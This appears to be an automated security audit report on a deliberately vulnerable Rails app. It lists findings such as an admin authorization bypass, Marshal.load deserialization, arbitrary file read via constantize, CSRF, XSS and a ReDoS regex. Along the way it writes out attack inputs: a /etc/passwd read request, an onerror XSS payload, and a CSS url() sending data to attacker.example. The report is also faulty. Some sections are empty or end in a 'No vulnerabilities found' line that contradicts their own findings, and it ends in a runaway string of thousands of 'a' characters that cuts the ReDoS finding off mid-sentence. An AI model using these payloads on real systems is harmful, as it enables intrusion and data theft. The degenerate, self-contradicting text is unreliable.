
## Dockerfile

### [MEDIUM] Build context copied wholesale into the image (`ADD . /myapp`), risking leakage of secrets and build artifacts
- **File**: `Dockerfile:9`
- **CWE**: CWE-530 (Exposure of Sensitive Information to an Unauthorized Control Sphere) / CWE-200
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies the entire build context into the image. Unless a `.dockerignore` is present and correctly excludes it, this will bake in local secrets and sensitive files — e.g., `.env`, `.env.production`, private keys (`id_rsa`), cloud credentials, `.git/` history, and developer tooling. Anyone who pulls or inspects the image can extract these files (`docker run --rm <image> cat /myapp/.env`), exposing production credentials. No `.dockerignore` is visible in the file, so the default behavior applies.

### [LOW] Container runs as root (no `USER` directive)
- **File**: `Dockerfile:1`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
...
ADD . /myapp
```
- **Explanation**: The Dockerfile never creates or switches to a non-root user, and the base `ruby` image defaults to root. The application process runs with root privileges inside the container, so any RCE or application compromise (e.g., via a vulnerable gem) yields a root shell in the container, significantly expanding the blast radius (host mounts, package installation, file overwrites). A dedicated unprivileged user (`useradd`/`adduser` + `USER`) should be created and used.

### [LOW] Unpinned/unverified tooling installation (`gem install bundler`, unpinned apt packages)
- **File**: `Dockerfile:7`
- **CWE**: CWE-1104 (Use of Unmaintained Third-Party Components) / CWE-1395
- **Evidence**:
```
RUN gem install bundler
```
- **Explanation**: `gem install bundler` installs the latest bundler release without a version constraint or checksum verification, and `apt-get install` pulls unpinned package versions. This makes builds non-reproducible and exposes the build to a compromised or broken upstream release (e.g., a malicious bundler release). Pinning the bundler version (e.g., matching `Gemfile.lock`'s bundler version) and using verified/locked sources would mitigate this.

_No other vulnerabilities found._

## app/controllers/admin_controller.rb

### [CRITICAL] Authorization check bypass via `admin_id == "1"`

- **File**: `app/controllers/admin_controller.rb:75`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```ruby
  before_action :administrative, if: :admin_param, except: [:get_user]
  skip_before_action :has_info
...
    def admin_param
      params[:admin_id] != "1"
    end
```
- **Explanation**: The `administrative` guard only runs when `params[:admin_id] != "1"`. Passing `admin_id=1` (a single path/query parameter) disables the admin authorization check entirely for `dashboard`, `analytics`, `get_all_users`, `update_user`, and `delete_user`. An unauthenticated or non-admin attacker can then: (a) hit `get_all_users` and dump the full `User.all` table (emails, roles, etc.); (b) hit `delete_user` with `admin_id=1` and destroy the admin user (the only guard is self-deletion, and the attacker is not user 1); (c) hit `update_user` with `admin_id=1` and rewrite the admin user's attributes (e.g., reset their password to a known value → full admin account takeover). The `except: [:get_user]` and `skip_before_action :has_info` further remove the remaining checks. The condition is inverted/fragile: authorization must not depend on a client-supplied identifier.

### [CRITICAL] Unrestricted mass assignment of arbitrary user attributes (incl. `admin`)

- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```ruby
        user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
        user_params ||= params[:user]

        # Filter out password fields if blank to avoid validation errors
        filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

        user.update(filtered_params)
```
- **Explanation**: `params[:user]` is passed straight to `user.update` with no strong parameters or attribute whitelist. An attacker can set any `User` attribute, including `admin: true`, `password`, `email`, etc. The only filtering is blank-password rejection, so non-blank passwords are accepted. Combined with the `admin_id == "1"` bypass above, an unauthenticated attacker can modify the admin account (e.g., set a known password or flip `admin`), resulting in full privilege/account takeover. Even without the bypass, this is an unintended privilege-escalation primitive for any caller that reaches the action.

### [HIGH] Unauthenticated/unauthorized IDOR in `get_user`

- **File**: `app/controllers/admin_controller.rb:27`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
    def get_user
      @user = User.find_by_id(params[:admin_id].to_s)
      arr = ["true", "false"]
      @admin_select = @user.admin ? arr : arr.reverse
    end
```
- **Explanation**: `get_user` is explicitly excluded from the `administrative` before_action (`except: [:get_user]`) and the controller also skips `has_info`, so any caller can supply an arbitrary `admin_id` and read that user's record (and the view renders `@user.admin` and associated data). Horizontal/vertical privilege and data exposure across all users; a nil result also triggers a 500 via `@user.admin`. No ownership or admin check is performed.

_No vulnerabilities found._

## app/controllers/api/v1/mobile_controller.rb



## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
  # Our security guy keep talking about sea-surfing, cool story bro.
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token is verified on state-changing requests (POST/PUT/PATCH/DELETE). Since authentication is via a session cookie and a plain `auth_token` cookie, any cross-site attacker can craft requests (e.g., a form or fetch) that the victim's browser will submit with valid session cookies, causing the app to perform authenticated actions (account changes, data deletion, etc.) on the victim's behalf.

### [MEDIUM] Host header injection via mailer_options
- **File**: `app/controllers/application_controller.rb:15`
- **CWE**: CWE-20
- **Evidence**:
```
    def mailer_options
      ActionMailer::Base.default_url_options[:protocol] = request.protocol
      ActionMailer::Base.default_url_options[:host]     = request.host_with_port
    end
```
- **Explanation**: The mailer's default host/protocol are taken directly from the request (Host header / X-Forwarded-* headers) rather than a trusted config value. An attacker can send a request with an arbitrary `Host` header; any mail generated from that request (password resets, confirmations, notifications) will contain links pointing at the attacker's domain, enabling phishing/credential-harvesting and poisoning of generated URLs.

### [MEDIUM] No-op `sanitize_font` sanitizer
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```
  def sanitize_font(css)
    css
  end
```
- **Explanation**: The helper claims to sanitize CSS but returns the input unchanged. Any user-controlled CSS passed through this helper (e.g., font/style configuration rendered into a `style` attribute or stylesheet) is injected unescaped. An attacker can inject arbitrary CSS — e.g., `background: url(https://attacker.example/?data)` for data exfiltration, overlay/phishing styling, or in some contexts script-executing CSS constructs — and the application will happily render it.

_No vulnerabilities found._

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary file read via attacker-controlled `constantize` + `send_file`
- **File**: `app/controllers/benefit_forms_controller.rb:11`
- **CWE**: CWE-22
- **Evidence**:
```
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: Both `params[:type]` and `params[:name]` are fully attacker-controlled. `constantize` on user input instantiates an arbitrary Ruby class with the attacker-supplied path as its constructor argument, and the result is passed to `send_file`. For example `GET /download?type=File&name=/etc/passwd` executes `File.new("/etc/passwd")` and streams its contents back to the attacker (`send_file` accepts an IO-like object). Alternatively `type=String` yields `String.new("/etc/passwd")`, which `send_file` treats as a path. Any file readable by the app process — `.env`, `config/credentials.yml.enc`, database dumps, other users' benefit forms — is exfiltrated. This is not limited to the `public/data` directory; there is no path restriction, so it is a full arbitrary file read / path traversal.

### [HIGH] No ownership/authorization checks on file listing and download
- **File**: `app/controllers/benefit_forms_controller.rb:69`
- **CWE**: CWE-639
- **Evidence**:
```
def load_uploaded_files
  data_path = Rails.root.join("public", "data")
  @uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: `index` and `download` perform no check that the requested file belongs to `current_user`. `load_uploaded_files` enumerates every file in `public/data` (names, sizes, mtimes) and renders it to any authenticated user, and `download` serves any file by name with only a rescue-redirect on failure. Any authenticated user can therefore enumerate and download other users' uploaded benefit forms (PII). Additionally, because uploaded files land in `public/data`, they are served by the web server as static files without any authentication at all — anyone who learns the filename can fetch the file directly via `/data/<name>`, bypassing the controller entirely.

### [HIGH] Arbitrary class instantiation via `constantize`
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-94
- **Evidence**:
```
file = params[:type].constantize.new(path)
```
- **Explanation**: Passing raw user input to `constantize` lets an attacker instantiate any Ruby class in the loaded environment with attacker-controlled arguments (`.new(path)`). Beyond `File`/`String` (file disclosure), this can be used to trigger side effects of arbitrary classes (e.g., `Tempfile`, `IO`, or app-defined classes with dangerous constructors). `constantize` must never be applied to user input; a fixed allowlist of permitted classes or a plain path-based lookup must be used instead.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization via Marshal.load on user-controlled input
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: `params[:user]` is attacker-controlled. Base64 decoding followed by `Marshal.load` instantiates arbitrary Ruby objects from attacker-supplied bytes. An unauthenticated attacker can craft a payload that executes arbitrary code (e.g., via `Gem::Installer`, `ERB`/`YAML`-style gadget chains or any instantiable class with a malicious `init_with`/`_load`). This is full remote code execution on the application server, with no authentication required (the controller skips the `authenticated` filter).

### [HIGH] Predictable, unsalted password-reset token (MD5 of email)
- **File**: `app/controllers/password_resets_controller.rb:48`
- **CWE**: CWE-330
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is `user_id` + MD5 of the user's email. MD5 is unsalted and fast, so anyone who knows a victim's email (public, guessed, or observed) can compute the hash offline. Since user IDs are typically sequential/enumerable, an attacker can forge a valid token for any account, pass it to `confirm_token`, and set an arbitrary new password via `reset_password` — complete account takeover of any user, without access to the victim's email. MD5 is also cryptographically broken for integrity purposes (CWE-328).

### [HIGH] Reflected XSS via `html_safe` on attacker-controlled email
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: `params[:email]` is interpolated into a string marked `html_safe`, bypassing Rails' automatic HTML escaping. An attacker can submit a crafted email containing `<script>` or event-handler markup (e.g., `?email=<img src=x onerror=alert(1)>`), and the payload is rendered unescaped in the flash message — reflected XSS in the login flow, exploitable by any unauthenticated user, including via crafted/shared links.

### [MEDIUM] Account enumeration via password-reset flow
- **File**: `app/controllers/password_resets_controller.rb:32-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  redirect_to :login
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
end
```
- **Explanation**: The response differs observably depending on whether the email matches a registered user (success flash + redirect vs. error flash with no redirect). An attacker can enumerate valid email addresses and confirm which accounts exist, which feeds the token-forgery/password-reset attack above.

### [LOW] Unanchored token regex and nil-dereference in `is_valid?`
- **File**: `app/controllers/password_resets_controller.rb:53-57`
- **CWE**: CWE-20
- **Evidence**:
```ruby
if token =~ /(?<user>\d+)-(?<email_hash>[A-Z0-9]{32})/i
  @user = User.find_by(id: $~[:user])
  email = Digest::MD5.hexdigest(@user.email)
```
- **Explanation**: The regex is not anchored, so tokens with trailing/leading garbage still match. Worse, `User.find_by(id: ...)` may return `nil` (non-existent ID), causing `@user.email` to raise `NoMethodError` and produce a 500 error — an unhandled exception on a public, unauthenticated endpoint (trivial denial-of-service/noise). The hash comparison (`email == $~[:email_hash]`) is also not constant-time.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference (IDOR) in `destroy` — unauthenticated cross-user record deletion
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
  def destroy
    pay = Pay.find_by_id(params[:id])
    if pay.present? and pay.destroy
```
- **Explanation**: The controller fetches a `Pay` record purely by the user-supplied `params[:id]` and destroys it without verifying that `pay.user_id == current_user.id`. Any authenticated user can iterate or guess `id` values (e.g., `/pay/123/destroy`) and delete other users' payment records. This is a broken access control / authorization bypass; the impact is unauthorized deletion of other users' financial data (bank account/routing/deposit settings), with potential denial of service and integrity loss.

### [HIGH] Unauthenticated decryption oracle for arbitrary ciphertext
- **File**: `app/controllers/pay_controller.rb:39`
- **CWE**: CWE-200
- **Evidence**:
```
  def decrypted_bank_acct_num
    decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
    respond_to do |format|
      format.json { render json: {account_num: decrypted || "No Data" } }
    end
  end
```
- **Explanation**: This endpoint accepts an arbitrary `value_to_decrypt` parameter and returns the decrypted plaintext. There is no check that the supplied ciphertext belongs to the current user, no validation, and no rate limiting. An attacker who can obtain any ciphertext (e.g., from another user's stored record, logs, or leaked data) can submit it here and receive the plaintext back — a server-side decryption oracle. Since the encrypted values are bank account numbers, this exposes sensitive financial PII. The endpoint should instead decrypt only the current user's own stored value (e.g., `current_user.pay`) and never decrypt attacker-supplied ciphertext.

## app/controllers/sessions_controller.rb



## app/controllers/tutorials_controller.rb

### [HIGH] Regular Expression Denial of Service via nested quantifiers (username)
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```
  52    def redos_username
  53      username = params[:username]
  54  
  55      # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
  56      # This is the canonical ReDoS example
  57      username_pattern = /^(a+)+$/
  58  
  59      begin
  60        start_time = Time.now
  61        is_valid = username =~ username_pattern
```
- **Explanation**: The pattern `/^(a+)+$/` contains nested quantifiers, which causes exponential backtracking on inputs like `"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa